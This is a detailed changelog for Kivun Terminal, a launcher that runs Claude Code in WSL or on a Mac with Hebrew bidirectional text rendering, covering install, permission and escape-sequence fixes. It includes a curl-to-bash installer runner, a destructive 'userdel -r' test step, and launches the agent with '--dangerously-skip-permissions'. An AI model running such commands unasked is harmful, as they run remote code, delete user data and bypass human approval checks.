`kivun-claude-bidi/lib/detect-terminal.js` allowlist was Konsole-only; the wrapper exited code 5 before claude spawned on a stock Mac install, which is why Hebrew rendered LTR instead of RTL. Widened the allowlist by `TERM_PROGRAM`: `Apple_Terminal`, `iTerm.app`, `WezTerm`. 4 new fixtures in `kivun-claude-bidi/test/capability.test.js`.

### Mac postinstall

- Stale-config migration: appends missing canonical keys (`KIVUN_BIDI_WRAPPER`, `MAC_TERMINAL`, `TERMINAL_COLOR`, `FOLDER_PICKER`, `CLAUDE_FLAGS`) to existing `~/Library/Application Support/Kivun-Terminal/config.txt` without overwriting user edits - handles users whose config predates a key.
- BiDi self-test: pipes `Hello שלום world` through the Injector and logs `BiDi self-test: PASS|FAIL` to `/tmp/kivun_install.log`. Non-blocking; informational diagnostic.
- Removed dead `TEXT_DIRECTION` config key from the Mac config heredoc and `mac/README.md` config-keys list. The key is parsed by no Mac code path.

### CI

- `.github/workflows/build-mac.yml`: hard-fail step that extracts the launcher heredoc from the postinstall and greps for `kivun-claude-bidi` - closes the "green CI but launcher broken" gap that bit v1.1.0.

### Documentation

- Root `README.md` and `mac/README.md`: bilingual (English + Hebrew, `<div dir="rtl">`) unsigned-pkg install walkthrough - Apple menu → System Settings → Privacy & Security → Allow Anyway.

### Caveat

If `Apple_Terminal` turns out to render Unicode RLE/PDF/RLM marks as visible glyphs (rather than treating them as zero-width directional formatting), this fix will surface as visible black-square boxes around Hebrew runs instead of correct RTL rendering. Pending diagnostic from one user (`sarel-mac-mini`) with that exact symptom; rollback path is gating the `apple-terminal` allowlist entry behind an env var (e.g. `KIVUN_BIDI_WRAPPER_TERMINAL_APP_OK=1`).

## [1.2.0] - 2026-04-28

Auto-install bulletproofing + CI hardening. Single user-visible change: the launcher's Claude auto-install path no longer hangs forever on the new `claude.ai/install.sh` ("native build") that Anthropic shipped 2026-04-27. Path completes in 30-90s and verifies on disk; falls through to npm fallback on failure.

### Fixed: auto-install hang on Anthropic's new install.sh

User-reported (2026-04-27): launcher froze indefinitely at "Auto-installing Claude" on a fresh WSL Ubuntu when AUTO_INSTALL_CLAUDE=yes. CI reproduced the same hang on the same day.

**Final architecture (after 14 working iterations on PR #60):**

- `payload/kivun-install-claude.sh` — static install runner (NEW). Runs `timeout 600 bash -c '<curl + bash install.sh>' > /tmp/kivun-claude.log 2>&1`, writes exit code to `/tmp/kivun-install-rc`.
- `:_do_install` in `payload/kivun-terminal.bat` — invokes the runner via `wsl -d Ubuntu -- setsid -w bash <runner>`. The `setsid -w` (new session + wait) is the critical detail: `setsid` detaches install.sh's forked daemons from wsl.exe's interop relay session so wsl.exe returns cleanly when the install bash exits; `-w` makes setsid synchronous so `%ERRORLEVEL%` carries install.sh's actual exit code.
- No polling, no cmd-side sleep, no detachment. ONE wsl call, blocks for 30-90s, returns.

**Why earlier attempts failed:** v1.1.20 ran the install synchronously without `setsid`, so install.sh's forked daemons (post-install hooks holding the parent stdout fd) kept wsl.exe alive forever. v1.1.21–v1.1.30 tried backgrounded install + cmd-side polling, but a separate root-cause showed up: GitHub Actions runner uses Windows job objects per workflow step, and the launcher cmd was being killed when the "start launcher" step ended. v1.1.31 used `setsid` (no `-w`) so the wsl call returned in 230ms without waiting for install. v1.1.32 added `-w`. v1.1.33 restructured the test to keep the launcher alive in a single bash step. Each false start added a useful piece of historical commentary in the .bat — see comments around `:_do_install` for the full chronology.

### CI coverage added in this release

PR #60 added 4 new jobs to `.github/workflows/validate-launcher-windows.yml`:

- `test-no-claude-accept-install` — exercises auto-install end-to-end (the path that broke for the 2026-04-27 user)
- `test-claude-discovery-from-bashrc` — v1.1.6 active-discovery (PATH from .bashrc/.profile)
- `test-v1115-abort-and-v1116-dot-fallback` — root-refusal abort + WSL_PATH=. fallback
- `test-v1115-routes-through-uid-1000` — UID 1000 fallback when WSLg owner is root/empty
- `test-sh-scripts-refuse-root` — EUID guards in kivun-launch.sh + kivun-direct.sh

All 8 jobs green. Workflow path-triggers expanded to fire on changes to `payload/kivun-launch.sh` + `payload/kivun-direct.sh`.

### Documentation

- `docs/CHANGELOG.md` — collapses the v1.1.19–v1.1.33 development bumps into this single v1.2.0 release entry; the .bat's `:_do_install` comments preserve the full chronology of what was tried.

### Lessons added to launcher-bulletproofing memory

1. `setsid` without `-w` does NOT wait for the program — silent footgun if you want a synchronous wsl call.
2. GitHub Actions runner kills processes per step via Windows job objects. Detached `start /B` children die when the spawning step ends. For tests with slow paths, combine launch + poll into one shell step so the bash job stays alive.
3. `cmd /c "..."` from `shell: bash` works when `MSYS_NO_PATHCONV=1`; never write `cmd //c "..."` (cmd starts interactively, eats stdin).

## [1.1.18] - 2026-04-27

CI coverage added in PR #60 (the `validate-launcher-windows.yml` jobs that exercise the v1.1.14/v1.1.15/v1.1.16 launcher paths) caught a real production bug that no prior release surfaced: **the direct-fallback path runs with empty environment variables when Konsole apt-install fails.**

### Fixed: Konsole-install-fail → silent broken launch (the bug PR #60 caught)

**Symptom:** when `apt-get install -y konsole` failed inside WSL — possible on a CI runner with no GUI, on a flaky apt mirror, on a machine without sudo cached, or behind a network outage — the launcher logged `ERROR - Konsole installation failed`, then `INFO - Falling back to direct Claude execution`, then `INFO - Executing: claude --append-system-prompt`, then `COMPLETE - Claude session ended`. The user saw the launch "succeed" but no Claude window appeared.

**Cause:** the `goto :run_direct` at line 225 of `kivun-terminal.bat` jumped past:
- the path conversion block (which sets `WSL_PATH` and `INST_WSL`)
- the WSLg-user detection block (which sets `WSL_USER_FLAG`)

So `:run_direct` invoked `wsl -d Ubuntu bash kivun-direct.sh "" "<prompt>"` — bash with no `INST_WSL` prefix on the script path. WSL bash inherits cmd's cwd (the Windows install dir, mapped to `/mnt/c/Users/.../AppData/Local/Kivun-WSL/` or wherever cmd was running), looks for `kivun-direct.sh` relative to that cwd, doesn't find it, exits silently. The launcher logs `COMPLETE - Claude session ended` regardless because the wsl invocation's exit code wasn't checked — the same anti-pattern v1.1.1 was supposed to kill but only addressed for the `claude not found` branch.

**Fix:** moved the path conversion + line-ending fix + VcXsrv check + bash log path + WSLg-user detection blocks to **before** the Konsole check in `payload/kivun-terminal.bat`. Now both the Konsole-launch path and the direct-fallback path run with the same fully-resolved `WSL_PATH` / `INST_WSL` / `WSL_USER_FLAG`. As a side benefit, the v1.1.15 abort (no UID 1000 user) now fires before we try to install Konsole, instead of after — so users in that scenario don't watch a 30-second apt run before being told to create a non-root user.

**Why no earlier release caught this:** every prior CI job (`test-no-claude-no-konsole`, `test-existing-claude-no-reinstall`, etc.) either pre-installed Konsole or asserted on the pre-Konsole code path. The new `test-v1115-abort-and-v1116-dot-fallback` and `test-v1115-routes-through-uid-1000` jobs in PR #60 both exercise the **Konsole-install-fail → direct-fallback** path end-to-end, and immediately exposed that the v1.1.16 dot-fallback marker and the v1.1.15 user-detection markers never appeared in the log because the goto jumped over them.

### Lesson learned (added to launcher-bulletproofing memory)

`goto :label` in cmd is a one-way trapdoor. Any code after the call site that the goto jumps over might as well not exist for the post-goto code. When adding new launcher invariants (path conversion, user detection, etc.), put them BEFORE all conditional gotos that lead to paths needing those invariants — not after, with the assumption that the goto path will redo or skip the work. The "happy path runs every line; error paths skip lines" mental model is wrong for cmd.

### CI coverage already covers this fix

PR #60's three new jobs assert the post-fix behavior:
- `test-v1115-abort-and-v1116-dot-fallback`: now reaches the v1.1.16 `Path conversion returned '.'` log line on a `.` arg, and reaches the v1.1.15 abort message when no UID 1000 exists. Both were previously skipped by the goto.
- `test-v1115-routes-through-uid-1000`: now reaches the v1.1.15 `Will run as: kivuntest` log line. Previously skipped.
- `test-sh-scripts-refuse-root`: regex assertion fixed in PR #60 to match the actual `wsl -d Ubuntu --user root -- adduser yourname` message.

After v1.1.18 lands on main, PR #60 will rebase clean and turn green.

## [1.1.17] - 2026-04-27

Two regressions that surfaced from real install testing of v1.1.16. Both were caused by code I shipped in v1.1.16; both are fixed here.

### Fixed: v1.1.16 updater bat shipped LF-endings .bat → cmd silently skipped half the launcher

**Symptom:** users who ran `Kivun-Update-To-V1116.bat` reported the working directory was wrong (landed in `/home/<user>` instead of `%USERPROFILE%`-converted `/mnt/c/Users/<user>`), the icon didn't show, and Claude asked to trust the folder on every launch (because it was a different folder than before).

**Cause (the actual root, found by counting CRs in the deployed file):** the v1.1.16 updater downloaded `kivun-terminal.bat` via `curl -fsSL` from GitHub raw. **GitHub raw serves files with the repository's storage line endings — LF on Linux-flavored repos.** The original NSIS installer wraps shipped files in CRLF, but the updater didn't normalize. Result: the deployed `kivun-terminal.bat` had ALL LF endings (verified: 0 lines with `\r$` out of 658 total). cmd is *partially* tolerant of LF-only `.bat` files — some lines run, some don't — and the symptom is silent. In practice the `WORK_DIR` setup at line 53, the config-file read at line 80, and ~10 other early `:LOG` calls were all skipped, so the launcher fell through to the v1.1.16 path-conversion fallback (`~`) instead of the proper `%USERPROFILE%` branch.

**Fix in v1.1.17 updater:** explicitly normalizes the downloaded `.bat` to CRLF inside WSL via `tr -d '\r' | sed 's/$/\r/'` after `curl`. Belt-and-suspenders fix in `kivun-terminal.bat` itself: when `WORK_DIR` is empty or `.`, substitute `%USERPROFILE%` upstream BEFORE `wslpath` (instead of falling back to `~` after `wslpath` returns `.`). So even if a future updater bug ships LF-endings again, the launcher's surviving fragments still land users at their Windows home, not WSL home.

### Fixed (also retracted v1.1.16's "architectural limit" claim): Konsole window has no taskbar icon under WSLg

**v1.1.16 incorrectly documented the missing taskbar icon as a WSLg architectural limit.** It isn't. WSLg sets the Windows taskbar icon by matching window WM_CLASS (or Wayland app_id) against installed `.desktop` files' `StartupWMClass=` entry — a different mechanism than X11's `_NET_WM_ICON` (which the v1.1.7 path correctly sets but WSLg ignores). Konsole's default WM_CLASS is `konsole`, which matches the system's `org.kde.konsole.desktop` and uses Konsole's bundled icon — NOT ours.

**Fix in v1.1.17 `kivun-launch.sh`:**
1. Generates `~/.local/share/applications/kivun-terminal.desktop` with `Icon=<absolute path to kivun-icon.png>` and `StartupWMClass=kivun-terminal`.
2. Launches Konsole with `--name kivun-terminal` (Qt's WM_CLASS res_name flag).
3. WSLg matches the `kivun-terminal` WM_CLASS to our `.desktop` and uses our PNG for the Windows taskbar icon. Verified working April 27, 2026.

The original `python-xlib` `_NET_WM_ICON` path still runs as a fallback for users on `USE_VCXSRV=true` — VcXsrv reads `_NET_WM_ICON` directly. The two paths are complementary: `.desktop` for WSLg installs (the v1.1+ default), `_NET_WM_ICON` for VcXsrv installs.

### Lesson learned (carried into the launcher-bulletproofing memory entry)

When a doc says something is "architecturally not fixable", check first whether you've explored ALL the platform's mechanisms — not just the one you tried. v1.1.16 declared WSLg icon-setting unfixable based on testing two `_NET_WM_ICON` paths. The actual answer was a third mechanism (`.desktop` + WM_CLASS) that's the *standard* way Linux desktops associate icons with applications. "Not fixable" claims should require active disproof of all known APIs, not "I tried two things and they didn't work."

Also: when shipping an updater that pulls files from GitHub raw, ALWAYS normalize line endings explicitly. The repo-side storage endings are not the same as the installer-bundled endings.

## [1.1.16] - 2026-04-27

Two user-reported issues from real install testing on April 27, 2026.

### Fixed: working directory was the install dir instead of `$HOME` / right-clicked folder

**Symptom:** Konsole opened with the working directory set to `/mnt/c/Users/<you>/AppData/Local/Kivun-WSL` (the Kivun install directory) instead of your home directory or the folder you right-clicked.

**Cause (verified April 27, 2026 in WSL 2.6.3.0):** `wslpath ""` and `wslpath "."` both return the literal `.` string instead of empty. The .bat's check was `if "%WSL_PATH%"==""` (empty only) so a `.` value slipped through, got passed to bash, and `cd .` kept whatever cwd bash inherited from cmd — typically the install dir when launched via the Desktop shortcut.

**Fix:** added `if "%WSL_PATH%"=="."` fallback to the same home-directory-fallback branch in `payload/kivun-terminal.bat`. WORK_DIR upstream is also the harder fix to chase ("who is passing `.` or empty as `%~1`?"), but the defensive check at WSL_PATH covers both `wslpath` quirk cases regardless of upstream cause.

### Investigated and documented: Konsole title-bar/taskbar icon is blank under WSLg

**Symptom:** title bar and Windows taskbar entry for the Konsole window are blank/white instead of showing the orange Claude icon. Logs say `SUCCESS - Window icon set` but visually nothing.

**Diagnosis (verified via xprop on the live window):** the python-xlib path *does* set `_NET_WM_ICON` correctly with all four icon sizes (16/32/48/64) and valid pixel data. Confirmed via `xprop -name "Kivun Terminal" _NET_WM_ICON` showing the orange figure clearly in the ASCII preview. **WSLg's compositor (Weston → RDP → Windows) does not forward `_NET_WM_ICON` to either the title bar or the Windows taskbar.** Tried `--qwindowicon <path>` as a Qt-native alternative (sets the icon at Qt application level before X11 window creation) — also ignored by WSLg.

**Status:** WSLg architectural limit. Not Kivun-fixable. Documented in `docs/TROUBLESHOOTING.md`. **Native Linux KDE/GNOME installs are unaffected** — they show the icon correctly via `_NET_WM_ICON`. Only WSLg installs (most Windows Kivun users) get a blank Konsole-window icon, with the cmd "Launch Log" window keeping its icon from the Windows shortcut `.lnk` file.

The `--qwindowicon` experiment is removed from `payload/kivun-launch.sh` (was added speculatively earlier today) but a comment block remains explaining why we tried it and why it doesn't help, so future agents don't re-derive the failed spike.

### Why two issues were investigated together

User reported them in close succession during v1.1.15 testing. The path issue is the meaningful fix; the icon issue is a documented limit. Bundling both lets the v1.1.16 release ship the path fix immediately AND give a clear "this is what we tried, this is why it can't be fixed from our side" answer for the icon question.

## [1.1.15] - 2026-04-27

v1.1.14 was incomplete. Same user (`mipmip`) re-ran the launcher after the v1.1.14 update and **the same `--dangerously-skip-permissions cannot be used with root/sudo privileges` error happened again**, this time via the *fallback* path. Two bugs missed in v1.1.14:

1. **The WSLG_USER==root branch only triggered when WSLg ownership detection EXPLICITLY returned the string "root".** On mipmip's machine the detection returned **empty** (`WARNING - Could not detect WSLg owner, using default user` in the log), so the fallback never fired. The wsl invocation then ran with no `--user` flag, defaulting to root, where Claude refused.
2. **The direct-fallback path (line 458 of `kivun-terminal.bat`) ran `wsl -d Ubuntu bash kivun-direct.sh ...` with no `--user` flag at all** — bypassing whatever WSL_USER_FLAG the WSLg detection had set. So even if the Konsole launch path used a non-root user, the direct fallback when Konsole failed still went to root.

### Fixed

- **`payload/kivun-terminal.bat` v1.1.15**: simpler, exhaustive WSLG_USER detection. Discard any "root" or empty result; query `wsl --user root -- id -un 1000` to find the conventional first non-root user; if that's also empty, abort with the same copy-paste-able instructions for creating a non-root user. The logic is intentionally **flat** (no nested `if (...)` blocks containing `%VAR%` references) so cmd's parse-time vs runtime variable expansion can't introduce bugs the v1.1.14 nested-if version was vulnerable to.
- **`payload/kivun-terminal.bat` line 458**: direct-fallback path now passes `%WSL_USER_FLAG%` to wsl, mirroring the Konsole launch path. Both paths get the same resolved non-root user.
- **`payload/kivun-direct.sh` v1.1.15 (defense in depth)**: EUID==0 guard mirroring the one v1.1.14 added to `kivun-launch.sh`. If somehow upstream WSL changes break the .bat detection AND the .bat then routes through the direct fallback, this script still refuses to run Claude as root and prints the fix-instructions.

### Lesson learned (carried into the launcher-bulletproofing memory entry and CLAUDE.md note)

When a launcher fix targets a symptom from a single user report, walk through ALL execution paths that lead to the same symptom — not just the one in the bug report. v1.1.14 fixed the symptom for the Konsole-launch path but missed the direct-fallback path. Both could lead the same user to the same red Claude error. CI tests (`validate-launcher-windows.yml`) only exercise the Konsole-launch path because that's the happy path; the fallback path needs explicit consideration.

Also: cmd's parse-time `%VAR%` expansion inside `if (...) (...)` blocks bites every time. Use flat top-level statements when each step modifies the variable being checked.

## [1.1.14] - 2026-04-27

User-reported real install failure on a machine where `/mnt/wslg/runtime-dir` was owned by `root` (fresh Ubuntu setup, default WSL user is root, or distro from cloud-init). The launcher faithfully detected the WSLg owner and ran as root, the wrapper deployed to `/root/.local/share/kivun-terminal/...`, and Claude Code immediately exited with `--dangerously-skip-permissions cannot be used with root/sudo privileges for security reasons`. From the user's perspective: Kivun opens, prints "Claude exited with code 1", crashes.

### Fixed

- **`payload/kivun-terminal.bat` v1.1.14**: when `WSLG_USER` resolves to `root`, the launcher now queries `wsl -d Ubuntu --user root -- id -un 1000` to find the conventional first non-root user, and uses that for the WSL launch instead of root. If no UID-1000 user exists, the launcher aborts with a clear error message and copy-paste-able instructions for creating one (`adduser`, `usermod -aG sudo`, `ubuntu config --default-user`, `wsl --terminate`).
- **`payload/kivun-launch.sh` v1.1.14 (defense in depth)**: a guard at the top of the WSL-side launcher that refuses to run when `EUID=0`. If somehow the .bat detection is defeated upstream, or someone invokes the bash launcher directly via `wsl --user root -- bash kivun-launch.sh`, this prints the same fix-instructions and exits 1 before reaching Claude.

### Why this didn't surface earlier

Most Kivun users created their Ubuntu via the standard MS Store image, which prompts for a username on first run and creates UID 1000. WSLg ends up owned by that user. The WSLG_USER detection (added v1.1.4) Just Works and the launcher runs as the right user.

The reported case (user `mipmip`) had Ubuntu's default user as root — likely a fresh install that skipped the user-creation prompt, or a custom distro image. There the WSLG_USER detection returned `root`, the launcher dutifully passed `--user root`, and the chain failed with a confusing Claude error message instead of a clear "create a non-root user first."

### Test path (manual, no unit test for Windows .bat / WSL launch)

To reproduce + verify locally:

```cmd
REM 1. Reset to a "no non-root user" state (DESTRUCTIVE - back up first):
REM    wsl -d Ubuntu --user root -- userdel -r yourname
REM    ubuntu config --default-user root
REM 2. Run Kivun. Should now show the v1.1.14 error message with
REM    instructions instead of crashing with the Claude exit-code-1 message.
```

## [1.1.13] - 2026-04-27

> **Status:** USER-CONFIRMED WORKING. Verified against a real Hebrew Claude session on Konsole 23.08.5 (Ubuntu 24.04 LTS, April 27, 2026). The wrapper processes the actual user `dump.bin` cleanly: 55 cursor-forwards replaced + 98 SGR codes stripped, single attribute region per RTL line, English/code runs land at UAX #9 logical positions inside Hebrew sentences.

The actual word-order fix. v1.1.10–v1.1.12 chased the wrong cause. After enabling `KIVUN_BIDI_DUMP_RAW=on` and capturing the byte stream Claude actually emits in TUI mode, the root cause turned out to be cursor-forward CSI escapes — `\x1b[1C` instead of literal space characters between every word. 19 KB of one short Hebrew session contained **306 cursor-forward CSIs**. Konsole's BiDi engine treats each `\x1b[NC` as an attribute-region boundary the same way it treats SGR color changes — exactly the splitter that v1.1.10 FLATTEN_COLORS_RTL was supposed to eliminate, but FLATTEN only stripped CSI sequences ending in `m`.

That's why earlier deep-test fixtures rendered correctly but real Claude output kept misposition: the deep tests used plain `printf` with literal spaces. Claude's TUI does not.

### Added

- **CSI cursor-forward replacement on RTL lines** (extends the existing `KIVUN_BIDI_FLATTEN_COLORS_RTL` flag — same semantics, broader coverage). When the line's first strong char is Hebrew and `KIVUN_BIDI_FLATTEN_COLORS_RTL=on` (default), the wrapper now also intercepts CSI sequences ending in `C` and replaces each `\x1b[NC` with N literal space characters. Visually identical (cursor-forward moves over presumed-blank cells; spaces write to those same cells), but no attribute-region boundary so Konsole sees the entire RTL line as a single BiDi run and positions LTR runs (English/code/numbers) at their correct UAX #9 logical positions.
- **`Injector#cursorForwardReplacedCount` public counter** for tests + diagnostics, in addition to the existing `flattenedSgrCount`.
- **Regression test suite** (`kivun-claude-bidi/test/cursor-forward-rtl.test.js`, 9 tests) covering single + multi-column cursor-forward, default-no-param `\x1b[C`, no-touch on LTR lines, no-touch on other CSI cursor sequences (up/back/etc.), compound with SGR strip on the same line, and a verbatim-Claude-dump-pattern fixture.

### Why three earlier releases didn't catch this

- v1.1.10 (FLATTEN_COLORS_RTL) only handled CSI ending in `m`. It eliminated visible color codes from Hebrew lines but the cursor-forward CSIs Claude uses for inter-word spacing kept splitting BiDi runs.
- v1.1.11 (no per-run RLE/PDF on RTL lines) eliminated the wrapper-emitted attribute boundaries. But Claude's own cursor-forwards remained.
- v1.1.12 (Hebrew prompt formatting hint) tried to fix it by changing what Claude generates. It backfired — the long prompt confused Claude into reordering words. **Reverted: do not use the v1.1.12 prompt change in production. v1.1.13 ships the v1.1.10/v1.1.11 prompt unchanged.** The CHANGELOG keeps the v1.1.12 entry for history but treats that release as withdrawn.
- We needed `DUMP_RAW=on` (added in v1.1.10) plus a real Hebrew session to see the cursor-forward pattern. Without that diagnostic, we'd have kept guessing.

### Lesson learned (carried into the BiDi limits memory entry)

When a wrapper-rendered terminal output looks wrong even though all visible escapes are stripped, look for *invisible* CSI sequences that act as attribute-region boundaries. Cursor-forward (`...C`), cursor-back (`...D`), set/reset mode (`...h`/`...l`) all qualify. The dump-raw side log answers "what bytes are actually on the wire" — anything that looks like normal text in the dump but is actually an escape sequence is a candidate splitter.

## [1.1.12] - 2026-04-27

Hebrew system-prompt formatting hint. v1.1.11 closed the wrapper-side investigation: BiDi rendering is now correct for the bytes Claude actually emits. But Claude's mixed Hebrew/English output sometimes had unusual spacing patterns (`עדכוןsrc/components/Header.tsx` glued, `הזה-endpoint` with the demonstrative on the wrong side via hyphen) that look broken even though the wrapper renders them faithfully. Fix at the source: tell Claude how to format Hebrew/English mixed text via `--append-system-prompt`.

### Changed

- **Hebrew language prompt** (`payload/languages.sh` + `payload/kivun-terminal.bat`) now includes spacing/demonstrative-placement guidance:
  - Always insert a space between Hebrew text and a foreign token (`'הקובץ src/index.ts'`, not `'הקובץsrc/index.ts'`)
  - Place demonstratives like `הזה`, `הזאת`, `האלה` AFTER the foreign noun with a space (`'ה-endpoint הזה'`, not `'הזה-endpoint'`)
  - The `'ה-'` prefix attaches directly to a single foreign noun via hyphen with no space (`'ה-API'`, `'ה-backend'`); other Hebrew words must be space-separated from foreign tokens

The hint applies only when `RESPONSE_LANGUAGE=hebrew` is set in `config.txt`. Other languages and English-only sessions are unaffected.

### Why a prompt-only release

The wrapper itself shipped its full mixed-content fix in v1.1.11 (no per-run RLE/PDF on RTL lines). What was left was source-text quality from Claude — the wrapper preserves bytes faithfully, but if Claude generates `הזה-endpoint` it'll render exactly that, even though it's not idiomatic Hebrew. v1.1.12 nudges Claude toward better source text via the system prompt. Wrapper code unchanged from v1.1.11; this is a payload/config update only.

## [1.1.11] - 2026-04-27

THE actual mixed-content positioning fix. v1.1.10 reduced the problem (no more visible color codes on Hebrew lines) but real Claude output still mispositioned `Claude Code`, `React 19`, numbers, and other LTR runs inside Hebrew sentences. Investigation revealed the wrapper's own RLE/PDF brackets were causing what was left.

### The follow-up A/B test (April 2026 on Konsole 23.08.5)

After v1.1.10 shipped and the user reported residual misposition, ran `Kivun-BiDi-Deep-Test.bat` — three renderings of the same problem strings:

- **TEST A**: plain `printf` (no wrapper involvement at all)
- **TEST B**: RLM at line-start only
- **TEST C**: RLM + ONE RLE/PDF pair around the whole line

**All three rendered the LTR runs at their correct UAX #9 logical positions.** The thing that made v1.1.10 still broken was the wrapper's own habit of bracketing Hebrew runs *individually* — on a line like `אני משתמש ב-Claude Code-בעברית` it emitted `RLM + RLE + "אני משתמש ב-" + PDF + "Claude Code" + RLE + "-בעברית" + PDF`, creating multiple PDF/RLE transitions that Konsole treated as attribute-region boundaries (the same boundary class as SGR color changes that v1.1.10 fixed).

So per-run RLE/PDF brackets were *themselves* the attribute-region splitters that v1.1.10 was fighting. Removing them on RTL lines closes the loop.

### Added

- **`KIVUN_BIDI_BRACKET_RTL_RUNS` config option** (default `off`) — when off, Hebrew runs INSIDE RTL paragraphs no longer get individual RLE/PDF brackets. Line-start RLM + Konsole's native UAX #9 handle direction across the whole single-attribute line. Hebrew runs INSIDE LTR paragraphs (`Hello שלום world`) still get bracketed because the Hebrew is an exception in an LTR flow and *needs* the marker. Set to `on` if you want the legacy v1.1.0–v1.1.10 behavior back for some reason.
- **Regression test suite** (`kivun-claude-bidi/test/no-bracket-rtl-runs.test.js`, 12 tests) covering off/on modes, Hebrew-only lines, the `Claude Code` mid-Hebrew pattern, the `React 19` pattern, numbers + colon inside Hebrew, the legacy bracketing-still-applies-on-LTR-lines case, line-start RLM preservation, multi-line direction switching, and integration with v1.1.8 strip-bullet.

### Changed

- **All four pre-v1.1.11 test files** (`core.test.js`, `extended.test.js`, `strip-bullet.test.js`, `strip-incoming.test.js`, `flatten-colors-rtl.test.js`) now opt into legacy bracketing with `process.env.KIVUN_BIDI_BRACKET_RTL_RUNS = 'on'` at the top of the file. Their fixtures pre-date v1.1.11 and assert the per-run-bracket pattern; the new no-bracket-on-RTL behavior is exercised only by the new test/no-bracket-rtl-runs.test.js suite.
- **`runIsBracketed` instance flag added to Injector** so PDF emission only fires when the matching RLE was emitted. With per-run bracketing off on RTL lines, no RLE is emitted on entry → no PDF on exit.

### Why three releases instead of one

v1.1.9 (strip-incoming) ruled out "Claude is polluting the stream" — the stream is clean. v1.1.10 (flatten-colors) ruled out "ANSI SGR is splitting BiDi runs" — fixing it eliminated colors but not misposition. v1.1.11 (no per-run brackets) caught the actual cause: **the wrapper itself was a stream polluter from Konsole's perspective.** Each layer was needed to isolate the next layer; shipping incrementally let real-user evidence drive each decision rather than guessing all the layers at once.

## [1.1.10] - 2026-04-27

The mixed-content positioning fix we said was "blocked on Konsole 24+" turned out to be possible from the wrapper after all, once we identified the actual root cause. Plus a debug-only diagnostic for future investigation.

### The architectural finding (April 2026 A/B test on Konsole 23.08.5)

User's earlier screenshots showed English/code runs landing at the visual LEFT edge inside Hebrew sentences (e.g., `React 19` in `אנחנו עובדים עם React 19 ו-Next.js 15` ended up at column 1 from the right instead of the logical column 4). v1.1.9 strip-incoming proved Claude's stream wasn't the cause (no upstream bidi controls in real sessions). That left two hypotheses for what Konsole was doing wrong, distinguishable by an A/B test:

1. **Konsole's BiDi is broken across the line** — no wrapper trick can fix this; we'd be stuck waiting for newer Konsole.
2. **Konsole's BiDi is broken at color/SGR boundaries** — the wrapper can fix this by stripping SGR escapes from RTL lines so the whole line is a single attribute run.

The test (run via `Kivun-BiDi-Color-Test.bat`, available on request): same Hebrew/English mixed text rendered (a) plain — no SGR escapes — and (b) with Claude-style syntax-color SGR around the English runs. **The plain version positioned LTR runs correctly; the colored version misplaced them to the visual left.** Hypothesis #2 confirmed.

This matches what the freedesktop.org Terminal Working Group documented for Konsole upstream:

> "Applies BiDi on continuous runs of identical attributes. Any change in e.g. color (or even highlight with the mouse, or the cursor being positioned inside) stops and starts it anew, often resulting in a confusing and incorrect visual behavior." — [terminal-wg.pages.freedesktop.org/bidi/prior-work/terminals.html](https://terminal-wg.pages.freedesktop.org/bidi/prior-work/terminals.html)

So Konsole has no real BiDi engine; it just hands continuous-attribute regions to Qt's text layout, and Qt has no idea where a colored fragment logically belongs in the surrounding RTL paragraph. This is **not** a "newer Konsole fixes it" problem — it's architectural and KDE has shown no signs of changing it. Earlier docs/changelog notes saying "wait for Konsole 24.04+" were a wrong guess on my part.

### Added

- **`KIVUN_BIDI_FLATTEN_COLORS_RTL` config option** (default `on`) — strips ANSI SGR sequences (CSI sequences ending in `m`) from any line whose first strong char is Hebrew. Result: the whole RTL line is a single attribute run, Konsole's BiDi gets a clean line to work with, and LTR runs (English, code paths, numbers) land at their correct UAX #9 logical positions. Cursor positioning, screen clear, OSC window-title, and other non-SGR CSI sequences pass through unchanged. LTR lines are never touched. Trade-off: visible loss of syntax color on Hebrew lines. Most Hebrew-focused users prefer correct positioning over color; set this to `off` if your workflow is mostly English code and you want color back at the cost of broken positioning when Hebrew appears.
- **`KIVUN_BIDI_DUMP_RAW` config option** (default `off`) — debug-only counterpart to v1.1.9 strip-incoming. When `on`, every chunk Claude sends gets appended to `~/.local/state/kivun-terminal/bidi-raw-dump.bin` BEFORE strip-incoming/flatten-colors processing runs. Per-session `=== session start TIMESTAMP ===` and `=== session end TIMESTAMP ===` markers delineate runs. File auto-rotates to `.bin.old` when its size crosses 5 MiB at session start (bounds total disk use to ~10 MiB regardless of how long it's left on). Useful for diagnosing future render bugs where you need raw byte context, not just the strip log's count.
- **`KIVUN_BIDI_DUMP_RAW_FILE` env override** — points the dump at an alternate path. Used by the regression test suite to keep dumps off the user's real `~/.local/state` directory.
- **Regression test suite for flatten-colors** (`kivun-claude-bidi/test/flatten-colors-rtl.test.js`, 12 tests) covering on/off modes, single + multi-param SGR, mid-Hebrew SGR (the "color one word" pattern), the "React 19" inline-English-in-Hebrew pattern, no-touch on LTR lines, no-touch on non-SGR CSI (cursor/clear), no-touch on OSC, chunk-boundary-mid-CSI handling, multi-line direction switching, and integration with v1.1.8 strip-bullet.
- **Regression test suite for dump-raw** (`kivun-claude-bidi/test/dump-raw.test.js`, 7 tests) covering off/on modes, verbatim pre-strip byte capture, session marker placement, multi-chunk arrival order, the 5 MiB rotation guard, and the no-rotate-below-threshold case.

### Changed

- **Pre-existing tests in `core.test.js`, `extended.test.js`, and `strip-bullet.test.js` opt out of FLATTEN_COLORS_RTL** by setting `process.env.KIVUN_BIDI_FLATTEN_COLORS_RTL = 'off'` at the top of each file. Those tests pre-date v1.1.10 and assert the legacy SGR-passthrough behavior; the new on-by-default behavior is exercised in the new flatten-colors-rtl.test.js suite.
- **`_stepAfterLineStart` restructured to buffer-and-decide for CSI sequences** instead of byte-by-byte passthrough. Required so SGR sequences can be dropped as a unit (we don't know it's SGR until the final byte; without buffering we'd already have emitted ESC + [ + params before knowing).

### Updated honest framing

Earlier v1.1.8 and v1.1.9 changelog entries described the mixed-content positioning issue as "pending Konsole 24.04+ from a future Ubuntu LTS." That framing was incorrect — the bug is architectural in Konsole and the fix needed to be wrapper-side. v1.1.10 ships that fix.

### Inspection cookbook for KIVUN_BIDI_DUMP_RAW

Once `KIVUN_BIDI_DUMP_RAW=on` and a Kivun session has run, useful one-liners (in WSL):

```bash
# Full dump in a pager that handles ANSI escapes:
less -R ~/.local/state/kivun-terminal/bidi-raw-dump.bin

# Just the bidi control chars and 20 chars of context on each side:
grep -aPo '.{0,20}[\x{202A}-\x{202E}\x{2066}-\x{2069}].{0,20}' \
    ~/.local/state/kivun-terminal/bidi-raw-dump.bin

# Hex view (RLE = e2 80 ab, PDF = e2 80 ac, etc.):
